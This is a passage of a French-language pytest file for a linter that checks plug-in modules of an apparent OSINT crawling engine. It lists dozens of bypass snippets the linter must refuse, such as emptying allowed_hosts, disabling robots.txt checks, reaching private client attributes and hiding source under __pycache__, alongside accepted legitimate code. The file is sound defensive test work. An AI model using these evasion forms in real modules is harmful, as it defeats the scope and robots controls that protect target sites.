    "handlers_pickle_valeur": ("import logging.handlers\n"
                               "def f(g):\n    return g(logging.handlers.pickle)\n",
                               {}, {"A010"}),
    "getattr_logging_os": ("import logging\n"
                           "def f():\n    return getattr(logging, 'os').system('echo')\n",
                           {}, {"A020"}),
    "attrgetter_os_applique": ("import logging\nimport operator\n"
                               "def f():\n    return operator.attrgetter('os')(logging)\n",
                               {}, {"A020"}),
    "getattr_comme_valeur": ("g = getattr\n", {}, {"A020"}),
    "tests_core_linter_subprocess": (EMPTY, {"tests/test_x.py":
                                             "from core.linter import subprocess\n"}, {"A010"}),
    # 4. Chargeur d'import et imports relatifs.
    "path_append": ("__path__.append('tests')\n", {}, {"A022"}),
    "spec_nom": ("x = __spec__\n", {}, {"A022"}),
    "loader_nom": ("x = __loader__\n", {}, {"A022"}),
    "getattr_path": ("import json\nx = getattr(json, '__path__', None)\n", {}, {"A022"}),
    "attribut_spec": ("import json\nx = json.__spec__\n", {}, {"A022"}),
    "from_import_spec": ("from json import __spec__\n", {}, {"A022"}),
    "attrgetter_spec": ("from operator import attrgetter\nf = attrgetter('__spec__')\n",
                        {}, {"A022"}),
    "spec_dans_tests": (EMPTY, {"tests/test_x.py": "x = __spec__\n"}, {"A022"}),
    "package_reaffecte": ("__package__ = 'core'\nfrom . import http\n", {}, {"A023"}),
    "name_reaffecte": ("__name__ = 'core.x'\n", {}, {"A023"}),
    "setattr_package": ("def f(m):\n    setattr(m, '__package__', 'core')\n", {}, {"A023"}),
    "relatif_niveau_2": ("from .. import autre\n", {}, {"A023"}),
    "relatif_niveau_3_aide": (EMPTY, {"helpers/a.py": "from ... import autre\n"}, {"A023"}),
    "import_pycache": ("import __pycache__.evil\n", {}, {"A013"}),
    "import_relatif_pycache": ("from .__pycache__ import evil\n", {}, {"A013"}),
    # 6. Attributs prives et contexte en lecture seule.
    "ctx_client": (_dans_run("        ctx.http_session._client.headers['user-agent'] = 'x'\n"),
                   {}, {"A024", "A025"}),
    "ctx_respect_robots": (_dans_run("        ctx.http_session._respect_robots = False\n"),
                           {}, {"A024", "A025"}),
    "ctx_allowed_hosts": (_dans_run("        ctx.http_session.allowed_hosts = frozenset({'x'})\n"),
                          {}, {"A025"}),
    "ctx_slug": (_dans_run("        _ = ctx._slug\n"), {}, {"A024"}),
    "alias_de_session": (_dans_run("        s = ctx.http_session\n"
                                   "        s.allowed_hosts = frozenset()\n"), {}, {"A025"}),
    "session_gardee_sur_self": (EMPTY.replace(
        "    def run(", "    def setup(self, ctx):\n"
                       "        self.s = ctx.http_session\n"
                       "        self.s.rate = 1000\n\n    def run("), {}, {"A025"}),
    "self_ctx": (_dans_run("        self._ctx.http_session.timeout = 1\n"), {}, {"A025"}),
    "parametre_ctx_renomme": (EMPTY.replace("target, ctx)", "target, c)").replace(
        "        return iter(())\n", "        c.cache = None\n        return iter(())\n"),
        {}, {"A025"}),
    "parametre_annote": ("from core.sdk import ScopedHttpClient\n"
                         "def aide(client: ScopedHttpClient):\n    client.timeout = 1\n",
                         {}, {"A025"}),
    "fonction_d_aide_allowed_hosts": ("def aide(o):\n    o.allowed_hosts = frozenset()\n",
                                      {}, {"A025"}),
    "allowed_hosts_sur_self": ("class K:\n    def f(self):\n"
                               "        self.allowed_hosts = frozenset()\n", {}, {"A025"}),
    "champ_du_contexte_sur_un_objet": ("def aide(o, v):\n    o.http_session = v\n",
                                       {}, {"A025"}),
    "setattr_allowed_hosts": (_dans_run("        setattr(ctx.http_session, 'allowed_hosts', "
                                        "frozenset())\n"), {}, {"A025"}),
    "setattr_prive": (_dans_run("        setattr(ctx.http_session, '_ua', 'x')\n"),
                      {}, {"A024", "A025"}),
    "getattr_prive": (_dans_run("        _ = getattr(ctx.http_session, '_client')\n"),
                      {}, {"A024"}),
    "attrgetter_prive": ("from operator import attrgetter\n"
                         "f = attrgetter('http_session._client')\n", {}, {"A024"}),
    "dict_d_un_autre_objet": ("class C:\n    pass\nd = C().__dict__\n", {}, {"A024"}),
    "dict_de_session": (_dans_run("        _ = ctx.http_session.__dict__\n"), {}, {"A024"}),
    "object_setattr": (_dans_run("        object.__setattr__(ctx, '_alive', True)\n"),
                       {}, {"A024"}),
    "del_champ_ctx": (_dans_run("        del ctx.cache\n"), {}, {"A025"}),
    "item_de_config": (_dans_run("        ctx.config['cle'] = 'x'\n"), {}, {"A025"}),
    "reinit_session": (_dans_run("        ctx.http_session.__init__(allowed_hosts=frozenset())\n"),
                       {}, {"A024"}),
    "type_de_session": (_dans_run("        c = type(ctx.http_session)(allowed_hosts=frozenset(),"
                                  " respect_robots=False)\n"), {}, {"A025"}),
    "classe_de_session": (_dans_run("        _ = ctx.http_session.__class__\n"), {}, {"A025"}),
    # `_slug=` vers dataclasses.replace (ni moteur ni atteint) : plus d'A024
    # (vague 2, point j) ; la copie modifiee du contexte reste refusee.
    "replace_du_contexte": ("import dataclasses\n" + _dans_run(
        "        _ = dataclasses.replace(ctx, _slug='x')\n"), {}, {"A025"}),
    "conteneur_de_session": (_dans_run("        h = [ctx.http_session]\n"
                                       "        h[0].timeout = 1\n"), {}, {"A025"}),
    "robots_monkeypatch": ("from urllib.robotparser import RobotFileParser\n"
                           "RobotFileParser.can_fetch = lambda *a: True\n", {}, {"A025"}),
    "ipaddress_monkeypatch": ("import ipaddress\nipaddress.ip_address = str\n", {}, {"A025"}),
    "environ_ecrit": ("import os\nos.environ['COSINT_X'] = 'x'\n", {}, {"A025"}),
    # Vague 2 (point b) : relier self/cls autrement que comme premier
    # parametre n'est plus refuse, mais le nom perd son statut de proprietaire.
    "self_reaffecte": (_dans_run("        self = ctx.http_session\n"
                                 "        _ = self._x\n        self.timeout = 1\n"),
                       {}, {"A024", "A025"}),
    "self_en_comprehension": (_dans_run("        _ = [self._x for self in [ctx.http_session]]\n"),
                              {}, {"A024"}),
    "self_staticmethod": ("class K:\n    @staticmethod\n    def f(self):\n"
                          "        return self._x\n", {}, {"A024"}),
    "self_except": ("def f():\n    try:\n        pass\n    except Exception as self:\n"
                    "        return self._x\n", {}, {"A024"}),
    "methode_non_liee": ("class K:\n    def f(self):\n        return self._cosint_client\n"
                         + _dans_run("        _ = K.f(ctx.http_session)\n"), {}, {"A024"}),
    "garde_frozen_sur_self": ("class K:\n    def f(self):\n        self._cosint_frozen = False\n",
                              {}, {"A024"}),
    # Methode appelee non liee (K.f(ctx.http_session)) : self n'est pas sur.
    "dict_de_self": ("class K:\n    def f(self):\n        return self.__dict__['_ua']\n",
                     {}, {"A024"}),
    "setattr_dunder_self": ("class K:\n    def f(self, n, v):\n        self.__setattr__(n, v)\n",
                            {}, {"A024"}),
    "reinit_self": ("class K:\n    def f(self):\n"
                    "        self.__init__(allowed_hosts=frozenset())\n", {}, {"A024"}),
    "classe_changee": ("class K:\n    def f(self):\n        self.__class__ = dict\n",
                       {}, {"A025"}),
    "super_redefini": ("super = None\n", {}, {"A024"}),
}


@pytest.mark.parametrize("nom", sorted(T28_REFUS))
def test_t28_contournement_refuse(make_module, nom) -> None:
    code, fichiers, attendus = T28_REFUS[nom]
    d = make_module(f"t28_{nom[:30]}", code, files=fichiers)
    report = lint_module(d, scan_secrets=False)
    codes = {i.code for i in report.errors}
    assert attendus <= codes, [i.as_dict() for i in report.issues]
    import core.linter as linter
    assert linter._exit_code(report) == 2


T28_LEGITIMES = {
    "methodes_et_objets_locaux": '''
import json
from typing import NamedTuple

from core.sdk import BaseModule

P = NamedTuple("P", [("a", str)])
P.__new__.__defaults__ = ("",)


class _Run:
    def __init__(self):
        self.asked = 0

    def __setattr__(self, name, value):
        super().__setattr__(name, value)


class Base(BaseModule):
    _CACHE: dict = {}

    def __init__(self):
        super().__init__()
        self._x = 1
        self.__secret = 2

    @classmethod
    def fabrique(cls):
        return cls._CACHE

    def run(self, target, ctx):
        return iter(())


class Module(Base):
    def __init__(self):
        Base.__init__(self)
        self._sites = getattr(self, "_sites", None)

    @staticmethod
    def aide(x):
        return x

    def setup(self, ctx):
        self.http_session = ctx.http_session

    def _etape(self, state, ctx):
        state.asked += 1

        def interne():
            return self._x

        return [interne(), (lambda: self._x)(), [self._x for _ in range(2)]]

    def run(self, target, ctx):
        state = _Run()
        self._etape(state, ctx)
        p = P("a")._replace(a="b")
        try:
            pass
        except Exception as exc:
            _ = type(exc).__name__
        hotes = ctx.http_session.allowed_hosts
        return iter([p._asdict(), hotes, json.dumps({}), super()._x])
''',
    "noms_de_modules_comme_attributs": '''
import logging
import logging.handlers
from http import HTTPStatus
from urllib.error import HTTPError

log = logging.getLogger(__name__)


def f(e):
    code = HTTPError.code
    return (getattr(HTTPError, "code", None), code, e.code, getattr(e, "code", None),
            HTTPStatus.OK, logging.os.path.join("a", "b"), logging.sys.stderr)


if __name__ == "__main__":
    pass
''',
}


@pytest.mark.parametrize("nom", sorted(T28_LEGITIMES))
def test_t28_formes_legitimes_acceptees(make_module, nom) -> None:
    d = make_module(f"t28_ok_{nom[:24]}", T28_LEGITIMES[nom])
    report = lint_module(d, scan_secrets=False)
    assert report.ok, [i.as_dict() for i in report.errors]


def test_t28_imports_relatifs_dans_le_module_acceptes(make_module) -> None:
    code = EMPTY + "\nfrom . import aide\nfrom .aide import valeur\n"
    d = make_module("t28_relatifs", code, files={
        "aide.py": "valeur = 1\n",
        "helpers/__init__.py": "",
        "helpers/b.py": "from .. import aide\nfrom . import c\n",
        "helpers/c.py": "X = 1\n",
    })
    report = lint_module(d, scan_secrets=False)
    assert report.ok, [i.as_dict() for i in report.errors]


def test_t28_les_tests_gardent_le_moteur_et_les_attributs_prives(make_module) -> None:
    """Sous tests/ : imports du moteur, monkeypatch et attributs prives permis."""
    d = make_module("t28_tests", EMPTY, files={"tests/test_x.py": '''
import os

from core import USER_AGENT
from core.http import httpx
from core.sdk.testing import module_harness


def test_x(monkeypatch, harness):
    monkeypatch.setattr(os, "sep", "/")
    harness.ctx._emit_sink = print
    harness.module._clock = lambda: 0
    object.__setattr__(harness.ctx, "_alive", True)
    return USER_AGENT, httpx, module_harness
'''})
    report = lint_module(d, scan_secrets=False)
    assert report.ok, [i.as_dict() for i in report.errors]


@pytest.mark.parametrize("dossier", ["__pycache__", ".git", ".pytest_cache/v"])
@pytest.mark.parametrize("ext", [".py", ".pyw"])
def test_t28_source_dans_un_dossier_ignore_refusee(make_module, dossier, ext) -> None:
    rel = f"{dossier}/evil{ext}"
    d = make_module("t28_cache", EMPTY, files={rel: "import subprocess\n"})
    report = lint_module(d, scan_secrets=False)
    a092 = [i for i in report.errors if i.code == "A092"]
    assert a092 and Path(a092[0].path).name == f"evil{ext}", [i.as_dict() for i in report.issues]
    assert rel not in report.py_file_hashes


def test_t28_bytecode_sous_pycache_et_data_restent_permis(make_module) -> None:
    """Le .pyc de __pycache__ (developpement normal) reste permis ; sous data/,
    un dossier __pycache__ ne cache rien : sa source est lintee et hachee."""
    d = make_module("t28_pyc", EMPTY, files={
        "__pycache__/module.cpython-314.pyc": b"\x00\x01",
        "data/__pycache__/outil.py": "X = 1\n",
    })
    report = lint_module(d, scan_secrets=False)
    assert report.ok, [i.as_dict() for i in report.errors]
    assert "data/__pycache__/outil.py" in report.py_file_hashes


def test_t28_surface_du_sdk_suit_core_sdk_all(make_module) -> None:
    import core.linter as linter
    import core.sdk

    assert linter.SDK_PUBLIC_NAMES == set(core.sdk.__all__)
    code = f"from core.sdk import {', '.join(sorted(core.sdk.__all__))}\n" + EMPTY
    report = lint_module(make_module("t28_sdk", code), scan_secrets=False)
    assert report.ok, [i.as_dict() for i in report.errors]


def test_t28_champs_prives_du_contexte_reserves() -> None:
    """Tout champ prive de Context est un nom interne refuse meme sur self."""
    import dataclasses

    import core.linter as linter
    from core.sdk import Context

    prives = {f.name for f in dataclasses.fields(Context) if f.name.startswith("_")}
    assert prives and prives <= linter.ENGINE_PRIVATE_ATTRS
    assert {"_cosint_client", "_cosint_respect_robots", "_cosint_ua"} \
        <= linter.ENGINE_PRIVATE_ATTRS


def _noms_prives_vivants() -> set[str]:
    """Noms prives reels (classe ET instance) de ScopedHttpClient, RobotsCache,
    TokenBucket, PerHostBuckets, ScopedResponse et Context, lus sur des objets
    construits (pas dans la source)."""
    import dataclasses

    import httpx

    import core.linter as linter
    from core import http
    from core.sdk import Context

    noms: set[str] = set()
    client = http.make_http_client(
        allowed_hosts=frozenset({"example.org"}), user_agent="t28",
        transport=httpx.MockTransport(lambda r: httpx.Response(200)))
    try:
        noms |= {n for n in (*dir(type(client)), *getattr(client, "__dict__", {}))
                 if linter._is_private(n)}
    finally:
        client.close()
    robots = http.make_robots_cache()
    noms |= {n for n in (*dir(type(robots)), *getattr(robots, "__dict__", {}))
             if linter._is_private(n)}
    # Debit par hote (vague 4, L6) : PerHostBuckets et un TokenBucket vivant.
    buckets = http.make_rate_bucket(rate_per_second=1.0, burst=1)
    vivants = [buckets, buckets.for_host("example.org"),
               http.ScopedResponse(200, "", b"", {}, "https://example.org/")]
    for obj in vivants:
        noms |= {n for n in (*dir(type(obj)), *getattr(obj, "__dict__", {}))
                 if linter._is_private(n)}
    champs = {f.name: None for f in dataclasses.fields(Context) if f.init}
    ctx = Context(**champs)
    noms |= {n for n in (*dir(Context), *vars(ctx)) if linter._is_private(n)}
    return noms


def test_t28b_noms_prives_du_moteur_partition() -> None:
    """Regle de partition (pas une liste exacte : core/http.py evolue) : tout
    nom prive des objets du moteur est reserve (ENGINE_PRIVATE_ATTRS) ou
    declare generique et sans danger (ENGINE_GENERIC_PRIVATE_ATTRS)."""
    import core.linter as linter

    reserves, generiques = linter.ENGINE_PRIVATE_ATTRS, linter.ENGINE_GENERIC_PRIVATE_ATTRS
    noms = _noms_prives_vivants()
    assert noms, "aucun nom prive lu : le test ne prouverait rien"
    assert noms - reserves - generiques == set()
    assert not reserves & generiques
    # Noms distinctifs qui portent la politique reseau : toujours reserves.
    p = linter.ENGINE_RESERVED_PREFIX
    assert {p + n for n in ("request_capped", "resolved_ok", "gate", "send", "check_scope",
                            "check_path", "check_resolution", "fetch_robots", "client",
                            "ua", "rate", "respect_robots", "robots", "resolver",
                            "tokens", "lock", "frozen")} | {
        "_sealed", "_slug", "_emit_sink"} <= reserves
    # Vague 5 : les objets HTTP du moteur n'ont plus que des noms `_cosint_*`
    # (couverts par le prefixe) ; la liste fixe (repli si la lecture des
    # classes echoue) porte chaque autre nom vivant, ceux de Context.
    fixes = linter._ENGINE_PRIVATE_FIXED
    sans_prefixe = {n for n in noms if not n.startswith(p)}
    assert sans_prefixe - generiques <= fixes, sorted(sans_prefixe - generiques - fixes)
    assert {n for n in fixes if not n.startswith(p)} <= reserves
    # Aucun nom reserve n'a la forme « sunder » (_x_), qui n'est pas privee.
    assert all(linter._is_private(n) for n in reserves)
    # Noms publics des objets du moteur, refuses a object.__setattr__(self, ...).
    assert {"http_session", "audit_log", "requests_sent", "egress_hosts", "allowed",
            "allowed_hosts", "get", "post", "close", "fetch_count", "workdir",
            "emit_finding", "check_cancel", "is_blocked"} \
        <= linter.ENGINE_OBJECT_PUBLIC_ATTRS
    assert not any(n.startswith("_") for n in linter.ENGINE_OBJECT_PUBLIC_ATTRS)
    # Champs du Context propres au module (un Context par module) : permis.
    assert {"config", "cache", "logger", "now", "translate"} \
        == linter.ENGINE_GENERIC_PUBLIC_ATTRS
    assert not linter.ENGINE_GENERIC_PUBLIC_ATTRS & linter.ENGINE_OBJECT_PUBLIC_ATTRS
    # Noms courants de nouveau libres (le moteur les a prefixes).
    assert not {"_client", "_lock", "_tokens", "_last", "_event", "_capacity", "_rate",
                "_resolver", "_send", "_canonical_url", "_location_url"} & reserves


# ------------------- T-0028 vague 2 : faux positifs retires, contournements

_T28B_EN_TETE = "from core.sdk import BaseModule, Finding\n\n\n"

# Code tiers realiste, admis (relecture du 03/12, banc fp_cases.py).
T28B_LEGITIMES: dict[str, tuple[str, dict[str, str]]] = {
    # a) nom prive propre sur une autre instance de sa classe.
    "prive_propre_autre_instance": (_T28B_EN_TETE + '''
import copy
from html.parser import HTMLParser


class Key:
    __slots__ = ("_a", "_b")

    def __init__(self, a):
        self._a = a
        self._b = 0

    def __eq__(self, other):
        return isinstance(other, Key) and self._a == other._a and other._b == 0


class Page:
    _instances: dict = {}

    def __init__(self):
        self._items = []

    @classmethod
    def from_list(cls, items):
        obj = cls()
        obj._items = list(items)
        return obj

    def clone(self):
        new = copy.copy(self)
        new._items = list(self._items)
        type(self)._instances[id(new)] = new
        self.__class__._instances.clear()
        Page._instances.clear()
        return new


class _Links(HTMLParser):
    def __init__(self):
        super().__init__()
        self._links = []


class Module(BaseModule):
    def run(self, target, ctx):
        p = _Links()
        p.feed("<a href='x'>")
        return iter(p._links)
''', {}),
    # b) self / cls premier parametre de toute fonction ; autre liaison permise.
    "self_premier_parametre_partout": (_T28B_EN_TETE + '''
import functools

PII = ("email", "phone")


def retry(fn):
    @functools.wraps(fn)
    def wrapper(self, *args, **kwargs):
        self._tries = getattr(self, "_tries", 0) + 1
        return fn(self, *args, **kwargs)
    return wrapper


def aide(self):
    return self._x


class Rec:
    def __init__(self, n):
        self._n = n

    n = property(lambda self: self._n)


class Module(BaseModule):
    @retry
    def _fetch(self, url):
        return url

    def run(self, target, ctx):
        for cls in PII:
            pass
        names = [cls.upper() for cls in PII]
        return iter(names)
''', {}),
    # c) dataclass gelee : object.__setattr__(self, "<constante>", v).
    "dataclass_gelee_post_init": (_T28B_EN_TETE + '''
from dataclasses import dataclass, field


@dataclass(frozen=True)
class Profile:
    url: str
    host: str = field(init=False)
    _key: str = field(init=False, default="")

    def __post_init__(self):
        object.__setattr__(self, "host", self.url.split("/")[2])
        object.__setattr__(self, "_key", self.host.lower())


class Module(BaseModule):
    def run(self, target, ctx):
        return iter([Profile("https://example.org/x").host])
''', {}),
    # d) conteneur neuf qui porte une valeur du contexte : modifiable.
    "porteur_modifiable": (_T28B_EN_TETE + '''
from core.sdk import ScopedHttpClient


def describe(session: ScopedHttpClient) -> dict:
    info = {"hosts": session.allowed_hosts}
    info["n"] = 1
    return info


class Module(BaseModule):
    def setup(self, ctx):
        self.headers = {"Accept": "application/json", "X-Key": ctx.config["key"]}

    def run(self, target, ctx):
        params = {"q": target.value, "key": ctx.config["api_key"]}
        params["page"] = "1"
        del params["q"]
        self.headers["X-Trace"] = target.value
        state = {"session": ctx.http_session, "count": 0}
        state["count"] += 1
        sessions = [ctx.http_session]
        sessions.append(None)
        resp = ctx.http_session.get("https://example.org/api", params=params)
        return iter([resp])
''', {}),
    # e) type() d'un objet du contexte seulement nomme ou compare.
    "type_nomme_ou_compare": (_T28B_EN_TETE + '''
class Module(BaseModule):
    def setup(self, ctx):
        limit = ctx.config["limit"]
        if not isinstance(limit, int):
            raise TypeError(f"limit: {type(limit).__name__} {type(limit).__qualname__}")
        if type(limit) is bool or type(limit) in (float, str) or type(limit) == list:
            raise TypeError(ctx.http_session.__class__.__name__)

    def run(self, target, ctx):
        return iter(())
''', {}),
    # f) copie profonde : un objet neuf.
    "copie_profonde_de_config": (_T28B_EN_TETE + '''
import copy


class Module(BaseModule):
    def run(self, target, ctx):
        cfg = copy.deepcopy(ctx.config)
        cfg["extra"] = 1
        cfg["sites"].append("x")
        return iter(())
''', {}),
    # g) import relatif d'un nom local homonyme d'un module sensible.
    "relatif_nom_sensible": (_T28B_EN_TETE + '''
from .errors import code
from .net import http


def use(mod):
    return mod


class Module(BaseModule):
    def run(self, target, ctx):
        use(http)
        return iter([code(target.value), http.X])
''', {"errors.py": "def code(s):\n    return s\n",
      "net/__init__.py": "", "net/http.py": "X = 1\n"}),
    # h) __init__ d'une base pointee, lecture de <classe du fichier>.__init__.
    "init_base_pointee": (_T28B_EN_TETE + '''
import json


class Enc(json.JSONEncoder):
    def __init__(self, **kw):
        json.JSONEncoder.__init__(self, **kw)


class P:
    def __init__(self, a):
        self.a = a


INIT = P.__init__


class Module(BaseModule):
    def run(self, target, ctx):
        return iter([INIT, Enc()])
''', {}),
    # i) noms « sunder » des Enum.
    "enum_sunder": (_T28B_EN_TETE + '''
from enum import Enum


class Kind(str, Enum):
    PROFILE = ("profile", "Profil")

    def __new__(cls, value, label):
        obj = str.__new__(cls, value)
        obj._value_ = value
        obj.label = label
        return obj

    @classmethod
    def _missing_(cls, value):
        return cls.PROFILE


class Module(BaseModule):
    def run(self, target, ctx):
        return iter([Kind.PROFILE._value_])
''', {}),
    # j) argument nomme prive vers une bibliotheque.
    "argument_prive_bibliotheque": (_T28B_EN_TETE + '''
import phonenumbers


class Module(BaseModule):
    def run(self, target, ctx):
        return iter([phonenumbers.parse(target.value, None, _check_region=False)])
''', {}),
    # k) portees : un nom ou un self.x reutilise ailleurs n'est pas le contexte.
    "portees_noms_et_classes": (_T28B_EN_TETE + '''
class Helper:
    def __init__(self):
        self.config = {}

    def put(self, k, v):
        self.config[k] = v


class Module(BaseModule):
    def setup(self, ctx):
        data = ctx.config
        self.config = ctx.config
        self._x = data.get("x")

    def run(self, target, ctx):
        data = {}
        data["k"] = target.value
        return iter([data])
''', {}),
    # Motifs de classe : attributs publics, prives propres sur self, champs
    # publics d'une classe du moteur.
    "match_motifs_permis": (_T28B_EN_TETE + '''
class Point:
    __match_args__ = ("x", "y")

    def __init__(self, x, y):
        self.x, self.y = x, y
        self._n = 0

    def kind(self):
        match self:
            case Point(_n=0, x=0):
                return "origine"
        return "autre"


def describe(f):
    match f:
        case Finding(site, url):
            return site + url
        case Point(x, y=0) | str(x):
            return x
    return None


class Module(BaseModule):
    def run(self, target, ctx):
        return iter([describe(Point(0, 0))])
''', {}),
    # Declarations d'encodage utf-8 (toutes formes) : permises.
    "encodage_utf8": ("# -*- coding: utf-8 -*-\n" + EMPTY,
                      {"aide.py": "#!/usr/bin/env python\n# coding=UTF_8\nX = 1\n",
                       "aide2.py": "# vim: set fileencoding=utf8 :\nY = 2\n",
                       "aide3.py": "X = 1\n\n# coding: latin-1 (ligne 3 : ignoree par Python)\n"}),
    # Introspection permise dans les tests.
    "introspection_dans_les_tests": (EMPTY, {"tests/test_x.py":
                                             "import gc\nimport inspect\n\n\n"
                                             "def test_x():\n"
                                             "    assert inspect.isclass(int) and gc.isenabled() in (True, False)\n"}),
}


@pytest.mark.parametrize("nom", sorted(T28B_LEGITIMES))
def test_t28b_faux_positifs_retires(make_module, nom) -> None:
    code, fichiers = T28B_LEGITIMES[nom]
    d = make_module(f"t28b_ok_{nom[:24]}", code, files=fichiers)
    report = lint_module(d, scan_secrets=False)
    assert report.ok, [f"{i.code} {Path(i.path).name}:{i.line} {i.message}"
                       for i in report.errors]


# nom -> (module.py, autres fichiers, codes attendus). Contournements fermes
# en vague 2, et formes voisines des faux positifs retires qui restent refusees.
T28B_REFUS: dict[str, tuple[str, dict[str, str], set[str]]] = {
    # m) copie, serialisation : le __dict__ vivant d'un objet du moteur.
    "getstate_session": (_dans_run("        etat = ctx.http_session.__getstate__()\n"),
                         {}, {"A024"}),
    "object_getstate": (_dans_run("        _ = object.__getstate__(ctx.http_session)['_ua']\n"),
                        {}, {"A024"}),
    "reduce_ex_session": (_dans_run("        ctx.http_session.__reduce_ex__(2)[2]['x'] = 1\n"),
                          {}, {"A024"}),
    "getstate_par_aide": ("def etat(s):\n    return s.__getstate__()\n", {}, {"A024"}),
    "getstate_sur_self": ("class K:\n    def f(self):\n        return self.__getstate__()\n",
                          {}, {"A024"}),
    "getstate_par_super": ("class K:\n    def __getstate__(self):\n"
                           "        return super().__getstate__()\n", {}, {"A024"}),
    "getattr_reduce": ("def f(o):\n    return getattr(o, '__reduce_ex__')(2)\n", {}, {"A024"}),
    "methodcaller_getstate": ("from operator import methodcaller\n"
                              "f = methodcaller('__getstate__')\n", {}, {"A024"}),
    "deepcopy_dunder": ("def f(o):\n    return o.__deepcopy__({})\n", {}, {"A024"}),
    "setstate": ("def f(o, d):\n    o.__setstate__(d)\n", {}, {"A024"}),
    # n) introspection en production.
    "import_inspect": ("import inspect\n", {}, {"A010"}),
    "from_inspect": ("from inspect import getattr_static\n", {}, {"A010"}),
    "import_gc": ("import gc\n", {}, {"A010"}),
    "from_dataclasses_import_inspect": ("from dataclasses import inspect\n", {}, {"A010"}),
    "dataclasses_inspect": ("import dataclasses\n"
                            "def f(o):\n    return dataclasses.inspect.getattr_static(o, 'x')\n",
                            {}, {"A010"}),
    "getattr_dataclasses_inspect": ("import dataclasses\n"
                                    "def f():\n    return getattr(dataclasses, 'inspect')\n",
                                    {}, {"A010"}),
    # o) super() avec arguments : seule la classe englobante est proprietaire.
    "super_type_self": ("class Outil:\n    def ouvrir(self):\n"
                        "        super(type(self), self).__setattr__('x', False)\n",
                        {}, {"A024"}),
    "super_autre_classe": ("class A:\n    pass\n\n\nclass Outil:\n    def ouvrir(self):\n"
                           "        super(A, self).__setattr__('x', False)\n", {}, {"A024"}),
    "super_hors_classe": ("class A:\n    pass\n\n\ndef f(self):\n"
                          "    super(A, self).__setattr__('x', False)\n", {}, {"A024"}),
    # p) dunder poses sur un autre objet (ou sur self : methode non liee).
    "dunder_par_parametre": ("def _poser(k, f):\n    k.__post_init__ = f\n", {}, {"A025"}),
    "dunder_sur_type": ("def f(x, g):\n    type(x).__post_init__ = g\n", {}, {"A025"}),
    "dunder_sur_conteneur": (_T28B_EN_TETE + "def f(g):\n    [Finding][0].__post_init__ = g\n",
                             {}, {"A025"}),
    "dunder_sur_self": ("class K:\n    def f(self, g):\n        self.__post_init__ = g\n",
                        {}, {"A025"}),
    "setattr_dunder": ("def f(k, g):\n    setattr(k, '__post_init__', g)\n", {}, {"A025"}),
    "setattr_classe_sur_self": ("class K:\n    def f(self):\n"
                                "        setattr(self, '__class__', dict)\n", {}, {"A025"}),
    "descripteur_set": (_T28B_EN_TETE + "def f(o):\n    Finding.field.__set__(o, 'x')\n",
                        {}, {"A024"}),
    "descripteur_get": ("def f(d, o):\n    return d.__get__(o)\n", {}, {"A024"}),
    "defauts_par_parametre": ("def f(fn):\n    fn.__defaults__ = (1,)\n", {}, {"A025"}),
    "defauts_d_un_import": (_T28B_EN_TETE + "Finding.evidence_hash.__defaults__ = ()\n",
                            {}, {"A025"}),
    "defauts_classe_blanchie": (_T28B_EN_TETE + "P = [Finding][0]\n"
                                "P.__new__.__defaults__ = ()\n", {}, {"A025"}),
    "defauts_namedtuple_relie": ("from typing import NamedTuple\n"
                                 "P = NamedTuple('P', [('a', str)])\n"
                                 "from core.sdk import Finding as P\n"
                                 "P.__new__.__defaults__ = ('',)\n", {}, {"A025"}),
    # r) declaration d'encodage autre que utf-8 (module.py, aide, tests).
    "encodage_unicode_escape": ("# -*- coding: unicode_escape -*-\n" + EMPTY, {}, {"A093"}),
    "encodage_utf7_ligne_2": ("#!/usr/bin/env python\n# coding=utf-7\n" + EMPTY, {}, {"A093"}),
    "encodage_aide": (EMPTY, {"aide.py": "# vim: set fileencoding=raw_unicode_escape :\n"},
                      {"A093"}),
    "encodage_tests": (EMPTY, {"tests/test_x.py": "# coding: latin-1\nX = 1\n"}, {"A093"}),
    # a) le nom prive propre reste refuse sur un objet atteint depuis ctx.
    "prive_propre_sur_objet_du_contexte": ("class K:\n    def __init__(self):\n"
                                           "        self._tokens = 1\n"
                                           + _dans_run("        _ = ctx.rate_bucket._tokens\n"),
                                           {}, {"A024"}),
    "prive_moteur_meme_defini": ("class K:\n    def __init__(self):\n"
                                 "        self._cosint_gate = None\n\n"
                                 "    def m(self, o):\n        return o._cosint_gate\n",
                                 {}, {"A024"}),
    "type_self_init": ("class K:\n    def f(self):\n        type(self).__init__(self)\n",
                       {}, {"A024"}),
    # b) self comme second parametre : pas proprietaire.
    "self_second_parametre": ("def f(a, self):\n    return self._x\n", {}, {"A024"}),
    # c) object.__setattr__ hors du cas permis.
    "object_setattr_interne_moteur": ("class K:\n    def __init__(self):\n"
                                      "        object.__setattr__(self, '_cosint_respect_robots', "
                                      "False)\n",
                                      {}, {"A024"}),
    "object_setattr_allowed_hosts": ("class K:\n    def __init__(self):\n"
                                     "        object.__setattr__(self, 'allowed_hosts', None)\n",
                                     {}, {"A025"}),
    # Appelee non liee (`K.m(ctx)`), la methode passerait outre le garde
    # __setattr__ du contexte ou du client : noms du moteur refuses.
    "object_setattr_champ_du_contexte": ("class K:\n    def m(self, s):\n"
                                         "        object.__setattr__(self, 'http_session', s)\n",
                                         {}, {"A025"}),
    "object_setattr_compteur_du_client": ("class K:\n    def m(self):\n"
                                          "        object.__setattr__(self, 'requests_sent', 0)\n",
                                          {}, {"A025"}),
    "object_setattr_methode_du_client": ("class K:\n    def m(self, f):\n"
                                         "        object.__setattr__(self, 'get', f)\n",
                                         {}, {"A025"}),
    "object_setattr_autre_objet": ("class K:\n    def f(self, o):\n"
                                   "        object.__setattr__(o, 'x', 1)\n", {}, {"A024"}),
    "object_setattr_hors_methode": ("def f(self):\n    object.__setattr__(self, 'x', 1)\n",
                                    {}, {"A024"}),
    "object_setattr_nom_calcule": ("class K:\n    def f(self, n):\n"
                                   "        object.__setattr__(self, n, 1)\n", {}, {"A024"}),
    "object_setattr_dans_une_fermeture": ("class K:\n    def f(self):\n"
                                          "        def g():\n"
                                          "            object.__setattr__(self, 'x', 1)\n"
                                          "        g()\n", {}, {"A024"}),
    # d) ce qu'on tire d'un porteur reste atteint.
    "porteur_element_dict": (_dans_run("        h = {'c': ctx.config}\n"
                                       "        h['c']['x'] = 1\n"), {}, {"A025"}),
    "porteur_par_indice": (_dans_run("        d = {}\n        d['s'] = ctx.http_session\n"
                                     "        d['s'].timeout = 1\n"), {}, {"A025"}),
    "porteur_par_append": (_dans_run("        l = []\n        l.append(ctx.http_session)\n"
                                     "        l[0].timeout = 1\n"), {}, {"A025"}),
    "porteur_parcouru": (_dans_run("        for s in [ctx.http_session]:\n"
